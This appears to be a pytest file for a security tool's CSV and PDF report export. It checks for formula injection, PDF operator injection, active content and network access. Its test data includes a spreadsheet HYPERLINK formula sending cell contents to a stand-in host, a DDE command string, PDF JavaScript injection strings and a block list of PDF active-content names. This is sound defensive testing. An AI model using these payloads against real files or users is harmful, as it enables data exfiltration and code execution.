"""Exportação CSV e relatório PDF: injeção, estrutura, paginação e ausência de rede."""

from __future__ import annotations

import ast
import builtins
import csv
import hashlib
import io
import os
import re
import shutil
import socket
import subprocess
import zlib
from dataclasses import replace
from datetime import UTC, datetime, timedelta
from decimal import Decimal
from pathlib import Path
from typing import Any

import pytest

from perimetro.reports import ttf
from perimetro.reports.csv_export import HEADER, render_csv
from perimetro.reports.data import Export, FindingRow
from perimetro.reports.pdf import (
    COLUMNS,
    FONTS,
    fit,
    fit_width,
    pdf_string,
    render_pdf,
    to_winansi,
)

AT = datetime(2026, 12, 14, 23, 50, tzinfo=UTC)
SRC = Path(__file__).resolve().parents[1] / "src" / "perimetro" / "reports"


def row(**kw: Any) -> FindingRow:
    base: dict[str, Any] = {
        "tier": "P1",
        "score": Decimal("97.5"),
        "cve": "CVE-2024-3400",
        "rule": None,
        "confidence": "validado",
        "status": "aberto",
        "epss": Decimal("0.94"),
        "cvss": Decimal("10.0"),
        "kev": True,
        "first_seen": AT,
        "last_seen": AT,
        "hostname": "vpn.exemplo.pt",
        "ip": "192.0.2.10",
        "port": 443,
        "protocol": "tcp",
        "service": "https",
        "product": "nginx",
        "version": "1.18.0",
    }
    base.update(kw)
    return FindingRow(**base)


def export(*rows: FindingRow, org: str = "Exemplo, Lda.", truncated: bool = False) -> Export:
    return Export(organization=org, generated_at=AT, rows=rows, truncated=truncated)


# Valores que um alvo controla (banners, cabeçalhos) e tentam ser fórmulas.
FORMULAS = [
    '=HYPERLINK("http://evil.invalid/?x="&A1,"clique")',
    "+cmd|' /C calc'!A0",
    "-2+3",
    "@SUM(1+1)",
    "\t=1+1",
    "\r=1+1",
    " =1+1",
    "\uff1d1+1",
    "\uff0b1",
    "\uff0d1",
    "\uff20x",
]


# --- CSV ----------------------------------------------------------------------------


def _parse_csv(data: bytes) -> list[list[str]]:
    assert data.startswith(b"\xef\xbb\xbf")
    text = data.decode("utf-8")[1:]
    return list(csv.reader(io.StringIO(text, newline=""), delimiter=";"))


def test_csv_header_and_values() -> None:
    rows = _parse_csv(render_csv(export(row())))
    assert rows[0] == list(HEADER)
    record = dict(zip(rows[0], rows[1], strict=True))
    assert record["prioridade"] == "P1"
    assert record["kev"] == "sim"
    assert record["host"] == "vpn.exemplo.pt"
    assert record["porta"] == "443"
    assert record["ultima_detecao"] == "2026-12-14T23:50:00+00:00"
    assert record["prazo"] == "" and record["fora_do_prazo"] == "nao"
    assert len(rows) == 2


def test_csv_deadline_is_judged_at_export_time() -> None:
    late = row(due=AT - timedelta(days=1))
    on_time = row(due=AT + timedelta(days=2))
    rows = _parse_csv(render_csv(export(late, on_time)))
    records = [dict(zip(rows[0], r, strict=True)) for r in rows[1:]]
    assert [r["fora_do_prazo"] for r in records] == ["sim", "nao"]
    assert records[0]["prazo"] == "2026-12-13T23:50:00+00:00"


@pytest.mark.parametrize("payload", FORMULAS)
def test_csv_neutralises_formulas_in_every_field(payload: str) -> None:
    text_fields = ("hostname", "service", "product", "version", "rule", "status", "confidence")
    evil = row(**{f: payload for f in text_fields})
    rows = _parse_csv(render_csv(export(evil)))
    for cell in rows[1]:
        assert not cell.startswith(
            ("=", "+", "-", "@", "\t", "\r", "\uff1d", "\uff0b", "\uff0d", "\uff20")
        ), cell


def test_csv_structure_survives_separators_quotes_and_newlines() -> None:
    evil = row(product='a;b"c\nd\r\ne', version='"";;"')
    data = render_csv(export(evil, row()))
    rows = _parse_csv(data)
    assert len(rows) == 3
    assert all(len(r) == len(HEADER) for r in rows)
    record = dict(zip(rows[0], rows[1], strict=True))
    # Os controlos são removidos; o resto fica literal, dentro das aspas.
    assert record["produto"] == 'a;b"c d e'
    assert b"\n" not in data.replace(b"\r\n", b"")


def test_csv_marks_truncation() -> None:
    rows = _parse_csv(render_csv(export(row(), truncated=True)))
    assert rows[-1][0].startswith("# truncado")


# --- PDF: escrita segura de strings --------------------------------------------------


def test_pdf_string_escapes_delimiters_and_drops_controls() -> None:
    assert pdf_string("a(b)c\\d") == b"(a\\(b\\)c\\\\d)"
    assert pdf_string("x\ny\r\x00z\x1b[31m!") == b"(x y z!)"
    assert pdf_string("\u202eevil") == b"(evil)"
    assert to_winansi("ção · — …") == "ção · — …".encode("cp1252")
    assert to_winansi("漢字🙂") == b"???"


def test_fit_truncates_to_exact_width() -> None:
    assert fit("curto", 10) == "curto"
    cut = fit("x" * 50, 10)
    assert len(cut) == 10 and cut.endswith("…")


def test_fit_width_uses_the_real_font_width() -> None:
    assert fit_width("curto", "F1", 8, 100) == "curto"
    cut = fit_width("m" * 80, "F1", 8, 60)
    assert cut.endswith("…") and FONTS["F1"].width(to_winansi(cut), 8) <= 60


def _streams(pdf: bytes) -> list[bytes]:
    """Conteúdo das páginas (os streams das fontes têm /Length1 e ficam de fora)."""
    out = []
    for match in re.finditer(rb"/Length (\d+) /Filter /FlateDecode >>\nstream\n", pdf):
        start = match.end()
        out.append(zlib.decompress(pdf[start : start + int(match.group(1))]))
    return out


_page_streams = _streams


def _font_streams(pdf: bytes) -> list[bytes]:
    out = []
    pattern = rb"/Length (\d+) /Filter /FlateDecode /Length1 (\d+) >>\nstream\n"
    for match in re.finditer(pattern, pdf):
        start = match.end()
        data = zlib.decompress(pdf[start : start + int(match.group(1))])
        assert len(data) == int(match.group(2))
        out.append(data)
    return out


def _tokens(stream: bytes) -> tuple[list[bytes], list[bytes]]:
    """Tokenizador mínimo do conteúdo: devolve (operadores, strings)."""
    ops: list[bytes] = []
    strings: list[bytes] = []
    i = 0
    while i < len(stream):
        c = stream[i : i + 1]
        if c == b"(":
            depth, i, buf = 1, i + 1, bytearray()
            while depth:
                ch = stream[i : i + 1]
                if ch == b"\\":
                    buf += stream[i + 1 : i + 2]
                    i += 2
                    continue
                if ch == b"(":
                    depth += 1
                elif ch == b")":
                    depth -= 1
                    if depth == 0:
                        i += 1
                        break
                buf += ch
                i += 1
            strings.append(bytes(buf))
            continue
        match = re.match(rb"[A-Za-z]+|/[A-Za-z0-9]+|-?[0-9.]+|\s+", stream[i:])
        assert match is not None, stream[i : i + 20]
        token = match.group(0)
        if token[:1].isalpha():
            ops.append(token)
        i += len(token)
    return ops, strings


# Os únicos grupos de operadores que o escritor emite: texto, retângulo e linha.
_GROUPS = (
    [b"BT", b"Tf", b"rg", b"Td", b"Tj", b"ET"],
    [b"rg", b"re", b"f"],
    [b"RG", b"w", b"m", b"l", b"S"],
)


def assert_only_known_operators(stream: bytes) -> None:
    ops, strings = _tokens(stream)
    i = texts = 0
    while i < len(ops):
        for group in _GROUPS:
            if ops[i : i + len(group)] == group:
                i += len(group)
                texts += group[0] == b"BT"
                break
        else:
            raise AssertionError(ops[i : i + 6])
    # Cada string pertence a um Tj: nenhum dado fora de uma string de texto.
    assert texts == len(strings)


INJECTIONS = [
    ") Tj ET BT /F1 99 Tf 0 0 Td (pwned",
    "\\) Tj ET (",
    "((((",
    "))))",
    "\\",
    "endstream endobj 9 0 obj << /S /JavaScript /JS (app.alert(1)) >>",
    "x\n) Tj\nET",
]


@pytest.mark.parametrize("payload", INJECTIONS)
def test_pdf_data_cannot_inject_operators(payload: str) -> None:
    evil = row(hostname=payload, product=payload, version=payload, rule=payload, cve=None)
    pdf = render_pdf(export(evil, org=payload))
    for stream in _page_streams(pdf):
        assert_only_known_operators(stream)
    # Fora dos streams comprimidos não há nenhum dado: o payload não aparece em claro.
    assert b"JavaScript" not in pdf and b"pwned" not in pdf


FORBIDDEN_NAMES = [
    b"/JavaScript",
    b"/JS",
    b"/OpenAction",
    b"/AA",
    b"/URI",
    b"/Launch",
    b"/GoToR",
    b"/SubmitForm",
    b"/EmbeddedFile",
    b"/AcroForm",
    b"/Annots",
    b"/XObject",
    b"/RichMedia",
    b"/FontFile3",
    b"/Type1",
    b"/Type3",
]


def _without_streams(pdf: bytes) -> bytes:
    return re.sub(rb"stream\n.*?\nendstream", b"stream endstream", pdf, flags=re.DOTALL)


def test_pdf_structure_xref_and_no_active_content() -> None:
    pdf = render_pdf(export(row(), row(tier="P3", cve=None, rule="git-config")))
    assert pdf.startswith(b"%PDF-1.7\n")
    assert pdf.endswith(b"%%EOF\n")
    startxref = int(re.findall(rb"startxref\n(\d+)\n", pdf)[-1])
    assert pdf[startxref:].startswith(b"xref\n")
    entries = re.findall(rb"(\d{10}) 00000 n \n", pdf[startxref:])
    for number, offset in enumerate(entries, start=1):
        assert pdf[int(offset) :].startswith(b"%d 0 obj\n" % number)
    size = int(re.search(rb"/Size (\d+)", pdf).group(1))  # type: ignore[union-attr]
    assert size == len(entries) + 1
    skeleton = _without_streams(pdf)
    for name in FORBIDDEN_NAMES:
        assert name not in skeleton, name
    # Só as quatro fontes fixadas, TrueType, embutidas byte a byte como no original.
    assert skeleton.count(b"/Type /Font ") == 4
    assert skeleton.count(b"/Subtype /TrueType") == 4
    assert skeleton.count(b"/FontFile2 ") == 4
    # Não simbólicas (32); a monoespaçada tem também FixedPitch (1).
    assert skeleton.count(b"/Flags 32 ") == 3 and skeleton.count(b"/Flags 33 ") == 1
    embedded = {hashlib.sha256(f).hexdigest() for f in _font_streams(pdf)}
    assert embedded == {digest for _, digest in ttf.PINNED.values()}


def test_pdf_paginates_and_counts_pages() -> None:
    rows = [row(hostname=f"h{i:04d}.exemplo.pt", port=1000 + i) for i in range(230)]
    pdf = render_pdf(export(*rows))
    count = int(re.search(rb"/Count (\d+)", pdf).group(1))  # type: ignore[union-attr]
    assert count == len(_streams(pdf)) >= 4
    texts = b"".join(b"".join(_tokens(s)[1]) for s in _streams(pdf))
    for i in range(230):
        assert b"h%04d.exemplo.pt" % i in texts
    assert b"P\xe1gina %d de %d" % (count, count) in texts


def _placed(pdf: bytes) -> list[tuple[str, float, float, float, bytes]]:
    """(fonte, tamanho, x, y, texto) de cada Tj, por ordem."""
    pattern = rb"BT /(F\d) ([0-9.]+) Tf [0-9. ]+ rg (-?[0-9.]+) (-?[0-9.]+) Td \("
    out = []
    for stream in _streams(pdf):
        strings = _tokens(stream)[1]
        heads = re.findall(pattern, stream)
        assert len(heads) == len(strings)
        for (font, size, x, y), text in zip(heads, strings, strict=True):
            out.append((font.decode(), float(size), float(x), float(y), text))
    return out


def _findings_page(pdf: bytes) -> list[tuple[str, float, float, float, bytes]]:
    """Os textos da primeira página com a tabela de achados (a que tem a coluna Host)."""
    page: list[tuple[str, float, float, float, bytes]] = []
    placed = iter(_placed(pdf))
    for stream in _streams(pdf):
        page = [next(placed) for _ in _tokens(stream)[1]]
        if any(p[4] == b"Host" for p in page):
            return page
    raise AssertionError("sem tabela de achados")


def test_pdf_columns_fit_the_page() -> None:
    long = "a" * 400
    pdf = render_pdf(export(row(hostname=long, product=long, version=long, ip="2001:db8::1")))
    assert sum(c.width for c in COLUMNS) <= 842 - 2 * 36
    starts = [36.0]
    for c in COLUMNS:
        starts.append(starts[-1] + c.width)
    placed = _findings_page(pdf)
    header_y = next(p[3] for p in placed if p[4] == b"Host")
    cells = [p for p in placed if p[3] <= header_y and p[1] <= 7.5 and p[3] > 40]
    for font, size, x, _, text in cells:
        column = max(i for i, start in enumerate(starts[:-1]) if start <= x + 0.01)
        width = FONTS[font].width(text, size)
        # Nenhuma célula invade a coluna seguinte (o texto longo é cortado com "…").
        assert x + width <= starts[column + 1], (text, column)
    texts = [c[4] for c in cells]
    assert any(t.endswith(b"\x85") and t.startswith(b"aaa") for t in texts)
    assert b"[2001:db8::1]:443/tcp" in texts


def test_pdf_empty_and_truncated_notes() -> None:
    texts = b"".join(_tokens(s)[1][0] for s in _streams(render_pdf(export())))
    assert texts  # tem pelo menos o título
    empty = b"".join(b"".join(_tokens(s)[1]) for s in _streams(render_pdf(export())))
    assert b"Sem achados registados." in empty
    trunc = b"".join(
        b"".join(_tokens(s)[1]) for s in _streams(render_pdf(export(row(), truncated=True)))
    )
    assert b"Use a exporta\xe7\xe3o CSV" in trunc


def test_pdf_is_deterministic() -> None:
    e = export(row(), row(port=8443))
    assert render_pdf(e) == render_pdf(e)
    assert render_pdf(e) != render_pdf(replace(e, organization="Outra"))


def test_pdf_is_readable_by_poppler(tmp_path: Path) -> None:
    # No CI o poppler-utils é instalado e o teste é obrigatório; localmente é opcional.
    if shutil.which("pdftotext") is None:
        if os.environ.get("CI"):
            pytest.fail("pdftotext em falta no CI")
        pytest.skip("poppler-utils não instalado")
    rows = [row(hostname=f"h{i}.exemplo.pt") for i in range(120)]
    path = tmp_path / "r.pdf"
    path.write_bytes(render_pdf(export(*rows, org="Organização Ótima, Lda.")))
    exe = shutil.which("pdftotext")
    assert exe is not None
    result = subprocess.run(  # noqa: S603 - ferramenta de teste, argumentos fixos
        [exe, "-layout", str(path), "-"], capture_output=True, check=True, timeout=30
    )
    assert b"Syntax Error" not in result.stderr and b"Error" not in result.stderr
    text = result.stdout.decode("utf-8")
    assert re.search(r"Organização\s+Organização Ótima, Lda\.", text)
    assert "Relatório de exposição externa" in text
    assert "h119.exemplo.pt" in text
    assert re.search(r"Página 1 de \d+", text)


# --- Sem rede e sem ficheiros -------------------------------------------------------


def test_rendering_uses_no_network_and_no_files(monkeypatch: pytest.MonkeyPatch) -> None:
    def blocked(*_: Any, **__: Any) -> Any:
        raise AssertionError("acesso a rede ou ficheiros durante a geração")

    monkeypatch.setattr(socket, "socket", blocked)
    monkeypatch.setattr(socket, "create_connection", blocked)
    monkeypatch.setattr(socket, "getaddrinfo", blocked)
    monkeypatch.setattr(builtins, "open", blocked)
    monkeypatch.setattr(io, "open", blocked)
    e = export(row(product="http://169.254.169.254/latest/meta-data/"), row(port=80))
    assert render_pdf(e).startswith(b"%PDF")
    assert render_csv(e).startswith(b"\xef\xbb\xbf")


ALLOWED_IMPORTS = {
    "__future__",
    "collections",
    "hashlib",
    "importlib",
    "struct",
    "collections.abc",
    "csv",
    "dataclasses",
    "datetime",
    "decimal",
    "functools",
    "io",
    "textwrap",
    "typing",
    "zlib",
    "perimetro.core.sanitize",
    "perimetro.db.session",
    "perimetro.reports",
    "perimetro.reports.data",
    "perimetro.reports.pdf",
    "perimetro.reports.compliance",
    "perimetro.reports.remediation",
}


def test_report_modules_import_nothing_that_can_reach_the_network() -> None:
    for path in SRC.glob("*.py"):
        tree = ast.parse(path.read_text(encoding="utf-8"))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                names = [a.name for a in node.names]
            elif isinstance(node, ast.ImportFrom):
                names = [node.module or ""]
            else:
                continue
            for name in names:
                assert name in ALLOWED_IMPORTS, f"{path.name}: {name}"


def test_preformatted_rows_keep_alignment_but_never_controls() -> None:
    assert to_winansi("a\nb\x85c  d\u0000", collapse=False) == b"a b c  d "


def test_cells_of_the_same_column_are_aligned() -> None:
    pdf = render_pdf(export(row(), row(hostname="outro.exemplo.pt", tier="P2")))
    placed = _findings_page(pdf)
    header = next(p for p in placed if p[4] == b"Host")
    hosts = [p for p in placed if p[4] in (b"vpn.exemplo.pt", b"outro.exemplo.pt")]
    assert len(hosts) == 2
    assert {p[2] for p in hosts} == {header[2]}
    tiers = [p for p in placed if p[4] in (b"P1", b"P2") and p[2] < header[2]]
    assert len({p[2] for p in tiers}) == 1


def test_long_organization_name_is_truncated() -> None:
    pdf = render_pdf(export(row(), org="W" * 200))
    texts = [t for s in _streams(pdf) for t in _tokens(s)[1]]
    # Cabeçalho corrido com 60 caracteres; na capa cabe em linhas, também cortado.
    assert b"W" * 59 + b"\x85" in texts
    assert any(t.endswith(b"W\x85") and t.count(b"W") < 59 for t in texts)
    assert all(len(t) < 120 for t in texts if t.count(b"W") > 10)


# --- Capa, índice e fichas de correção (ADR 0051) -------------------------------------


def _page_texts(pdf: bytes) -> list[list[str]]:
    return [[t.decode("cp1252") for t in _tokens(s)[1]] for s in _streams(pdf)]


def test_cover_contents_point_to_the_right_pages() -> None:
    rows = [row(hostname=f"h{i}.exemplo.pt") for i in range(90)]
    rows.append(
        row(
            tier="P4",
            cve=None,
            rule="dns-caa-em-falta",
            status="risco_aceite",
            decision_why="Motivo.",
        )
    )
    pages = _page_texts(render_pdf(export(*rows)))
    cover = pages[0]
    start = cover.index("Neste relatório") + 1
    entries = list(zip(cover[start::2], cover[start + 1 :: 2], strict=False))
    listed = [(title, int(n)) for title, n in entries if n.isdigit()]
    assert [t for t, _ in listed] == [
        "Resumo",
        "Achados por prioridade",
        "Correções",
        "Riscos aceites e falsos positivos",
    ]
    for title, number in listed:
        assert title in pages[number - 1], (title, number)


def test_fix_cards_are_never_split_between_pages() -> None:
    rules = [
        "git-config",
        "http-hsts-em-falta",
        "tls-versao-antiga",
        "dns-dmarc-em-falta",
        "servico-exposto-redis",
    ]
    rows = [row(cve=None, rule=r, kev=False) for r in rules]
    rows += [row(cve=f"CVE-2024-{i:04d}") for i in range(1000, 1020)]
    pages = _page_texts(render_pdf(export(*rows)))
    first = next(i for i, p in enumerate(pages) if i and "Correções" in p)
    for page in pages[first:]:
        # Cada ficha começa pela prioridade e traz os seus factos na mesma página.
        cards = sum(1 for t in page if "ocorrência" in t)
        assert cards and page.count("Onde") == page.count("Referências") == cards
        body = [t for t in page if t not in ("Correções", "Relatório técnico")]
        assert body[0] == "P1" or "Correções" in page


def test_technical_report_shows_signals_and_deadline() -> None:
    late = row(due=AT - timedelta(days=2))
    texts = [t for p in _page_texts(render_pdf(export(late, row(status="corrigido")))) for t in p]
    assert "94,0%" in texts and "10,0" in texts and "2026-12-12" in texts
    assert (
        "nvd.nist.gov/vuln/detail/CVE-2024-3400; ISO 27001 A.8.8, A.5.7; NIS2 21.º(2)(e)" in texts
    )
    i = texts.index("fora do prazo")
    assert texts[i - 1] == "1"  # o corrigido não conta


def test_decision_justification_is_never_cut() -> None:
    why = " ".join(f"palavra{i}" for i in range(120))
    pdf = render_pdf(export(row(status="risco_aceite", decision_why=why)))
    joined = " ".join(t for p in _page_texts(pdf) for t in p)
    assert all(f"palavra{i}" in joined for i in range(120))
